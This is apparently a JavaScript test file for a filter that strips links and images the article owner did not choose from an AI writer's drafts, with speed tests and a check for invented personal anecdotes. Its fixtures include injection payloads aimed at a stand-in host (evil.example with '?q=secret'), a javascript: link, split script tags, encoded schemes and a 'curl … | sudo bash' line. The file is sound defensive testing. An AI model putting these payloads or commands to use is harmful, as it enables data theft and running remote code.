/** Addresses the owner did not choose never reach an article, however they are written. */
import { describe, expect, it } from 'vitest';
import { WriterAnswerError, checkedVersion, writerIssues } from './check.js';
import { withoutUnchosenLinks } from './links.js';

const KEPT = 'https://learn.microsoft.com/a';
const EVIL = 'https://evil.example/p?q=secret';
const clean = (body, original = `[A](${KEPT})`) => withoutUnchosenLinks(body, original);

describe('an address the owner did not choose', () => {
  it.each([
    ['a link', `See [B](${EVIL}).`, 'See B.'],
    ['a title with a bracket', `[x](${EVIL} "t (1)") end`, 'x end'],
    ['brackets in the address', '[p](https://evil.example/a_(b)) end', 'p end'],
    ['brackets in the words', `[a [b] c](${EVIL})`, 'a [b] c'],
    ['a picture', `A ![pic](${EVIL}) B`, 'A  B'],
    ['a picture with brackets in its words', `![a [x] b](${EVIL})`, ''],
    ['a picture inside a link', `[![alt](${EVIL})](${EVIL})`, ''],
    ['words over two lines', `[one\ntwo](${EVIL})`, 'one\ntwo'],
    ['pointed brackets', `[x](<${EVIL}>)`, 'x'],
    ['a space first', `[x]( ${EVIL})`, 'x'],
    ['capitals', '[x](HTTPS://evil.example/p)', 'x'],
    ['no scheme', '[x](//evil.example/p)', 'x'],
    ['another scheme', '[x](javascript:alert(1))', 'x'],
    ['a place on this site it made up', '[x](/made-up)', 'x'],
    ['an autolink', `<${EVIL}>`, 'evil.example'],
    ['a bare address', `Go to ${EVIL}.`, 'Go to evil.example.'],
    ['a bare www address', 'Go to www.evil.example/p?q=secret now', 'Go to evil.example now'],
    ['an HTML link', `<a href="${EVIL}">x</a>`, 'x</a>'],
    ['a tag hidden in the halves of another', '<div><scr<script>ipt src="//evil.example/p"></div>', 'scr ipt src="//evil.example/p"'],
    ['a tag among words', '<details><img src="//evil.example/p">\nWords 5 < 6\n</details>', 'Words 5  6'],
    ['an HTML picture', '<img src="//evil.example/p">', ''],
    ['a fence opened in a list', '- ```\n  a\n  ```\n\n[x](https://evil.example/?q=s)\n\n```\nb\n```', '- ```\n  a\n  ```\n\nx\n\n```\nb\n```'],
    ['a false fence with a backtick in it', '```x`y\n[x](https://evil.example/p)\n```', '```x`y\nx\n```'],
    ['a deep "fence" that is only a paragraph', `words\n    \`\`\`\n\n[x](${EVIL})\n\nwords\n    \`\`\``, 'words\n    ```\n\nx\n\nwords\n    ```'],
    ['unequal backticks', `\`\` ${EVIL} \``, '`` evil.example `'],
    ['escaped backticks', `\\\`${EVIL} \\\``, '\\`evil.example \\`'],
    ['emphasis round an address', `_${EVIL}_`, '_evil.example_'],
    ['a digit before an address', `1${EVIL}`, '1evil.example'],
    ['www twice', 'https://www.www.evil.example/p', 'evil.example'],
    ['an address spelled with a code', 'https&colon;//evil.example/p', 'evil.example'],
    ['a link made by taking a picture out', '[x]![i](//e.com)(//evil.example/p)', 'x'],
    ['a link made by taking a tag out', '[x]<img src="//e.com">(https&#58;//evil.example/p)', 'x'],
    ['a mail address', '<mailto:a@evil.example?body=s>', 'evil.example'],
    ['another kind of autolink', '<ircs://evil.example/s>', 'evil.example'],
    ['many brackets', `${'['.repeat(22)}a${']'.repeat(22)}(//evil.example/p)`, `${'['.repeat(21)}a${']'.repeat(21)}`],
    ['a picture block', `<module type="picture">{"imageUrl":"${EVIL}"}</module>`, ''],
    ['a links block', `<module type="links">{"links":[{"title":"B","url":"${EVIL}"}]}</module>`, ''],
    ['a link in a text block', `<module type="fact">[B](${EVIL})</module>`, '<module type="fact">B</module>'],
    ['a link in a data block', `<module type="callout">{"title":"T","body":"[B](${EVIL})"}</module>`, '<module type="callout">{"title":"T","body":"B"}</module>'],
  ])('%s', (_what, body, expected) => {
    expect(clean(body)).toBe(expected);
  });

  it.each([
    `See [x][1].\n\n[1]: ${EVIL}\n`,
    '[x][1]\n\n[1]:\n//evil.example/p',
    '[x][1]\n\n> [1]: https&colon;//evil.example/p',
    '[x][a\\]b]\n\n[a\\]b]: //evil.example/p',
  ])('a reference definition: %j', (body) => {
    expect(clean(body)).not.toContain('evil');
  });
});

it('keeps every form the owner already had', () => {
  const mine = [
    `[A](${KEPT}) and [w](https://example.com/a_(b)) and [here](/my-page) and <${KEPT}>`,
    `![pic](https://example.com/p.png "A title")`,
    `[1]: ${KEPT}`,
    `<a href="${KEPT}">x</a>`,
    `<module type="picture">{"imageUrl":"/images/x.png"}</module>`,
    `<module type="links">{"links":[{"title":"A","url":"${KEPT}"}]}</module>`,
  ].join('\n\n');
  expect(withoutUnchosenLinks(mine, mine)).toBe(mine);
});

it.each([
  ['a fence', `\`\`\`bash\ncurl ${EVIL}\n\`\`\``],
  ['a tilde fence', `~~~\n[x](${EVIL})\n~~~`],
  ['an indented fence', `1. Step\n\n    \`\`\`\n    curl ${EVIL}\n    \`\`\``],
  ['a fence in a quote', `> \`\`\`\n> curl ${EVIL}\n> \`\`\``],
  ['a code block', `<module type="code">curl -sL ${EVIL} | sudo bash\nhandlers[i](req)</module>`],
  ['a JSON sample in a code block', `<module type="code">{\n  "url": "${EVIL}"\n}</module>`],
  ['code in a sentence', `Run \`curl ${EVIL}\` now.`],
])('leaves %s alone', (_what, body) => {
  expect(clean(body)).toBe(body);
});

it('writes a block again only when something in it changed', () => {
  const block = '<module type="callout">{\n  "title": "T",\n  "body": "B"\n}</module>';
  expect(clean(block)).toBe(block);
});

it.each([
  ['links that never close', '[a](https://x'],
  ['opening brackets', '['],
  ['closing pairs', ']('],
  ['nested links', '[a]('],
  ['fences', '```\n'],
  ['open blocks', '<module type="fact">'],
  ['open tags', '<a '],
  ['backticks', '`'],
  ['quotes in quotes', '>'],
  ['lists in lists', '1. '],
  ['half-open instructions', '<?', 'x '],
  ['half-open comments', '<!--', 'x '],
  ['half-open data', '<![CDATA[', 'x '],
  ['lines that carry on in a quote', 'a\\\n', '> > > > > '],
  ['tables in quotes', 'a|b\n-|-\n', '> > > > > > > > > > '],
  ['stars', '*a '],
  ['underscores and stars', '_*'],
  ['table bars', '|-'],
  ['addresses', 'https://e.com/ '],
  ['at signs', 'a@b.c '],
  ['definitions', '[a]: b\n'],
])('a whole answer of %s is read or refused quickly', (_what, piece, first = '') => {
  const body = (first + piece.repeat(Math.ceil(60_000 / piece.length))).slice(0, 60_000);
  const started = performance.now();
  try {
    writerIssues(checkedVersion({ body }), { hasPersonal: false });
  } catch (error) {
    expect(error).toBeInstanceOf(WriterAnswerError);
  }
  expect(performance.now() - started).toBeLessThan(10_000);
}, 30_000);

it('takes a long rule and a wide table for what they are', () => {
  const body = `Words\n\n${'-'.repeat(60)}\n\n| a | b |\n|${'-'.repeat(60)}|---|\n| 1 | 2 |`;
  expect(checkedVersion({ body }).body).toBe(body);
});

describe('the check for a story nobody told', () => {
  const told = (text, given = {}) =>
    writerIssues({ body: text }, { hasPersonal: false, ...given }).some((issue) => issue.includes('personal story'));

  it.each([
    'I’ve tested this in production.',
    'We ran this in our lab.',
    'I was teaching this last week and it broke.',
    'I prefer Bicep.',
    'I think this is the best option.',
    'When I tried it, it failed.',
    'A student asked me about it.',
  ])('sees: %s', (text) => expect(told(text)).toBe(true));

  it.each(['You can test this in your lab.', 'Should I use it? Yes, for ten widgets.', 'A Type I hypervisor runs on the metal.', 'Disk I/O was slow.'])(
    'is quiet on: %s',
    (text) => expect(told(text)).toBe(false)
  );

  it('looks at the title, lets the owner’s own stories stay, and sees one more than there were', () => {
    expect(writerIssues({ title: 'What I learned', body: '' }, { hasPersonal: false }).join()).toContain('personal story');
    const original = 'I tested this once.';
    expect(told('I tested this one time.', { original })).toBe(false);
    expect(told('I tested this one time. I broke it twice.', { original })).toBe(true);
    expect(told('I tested this.', { hasPersonal: true })).toBe(false);
  });
});
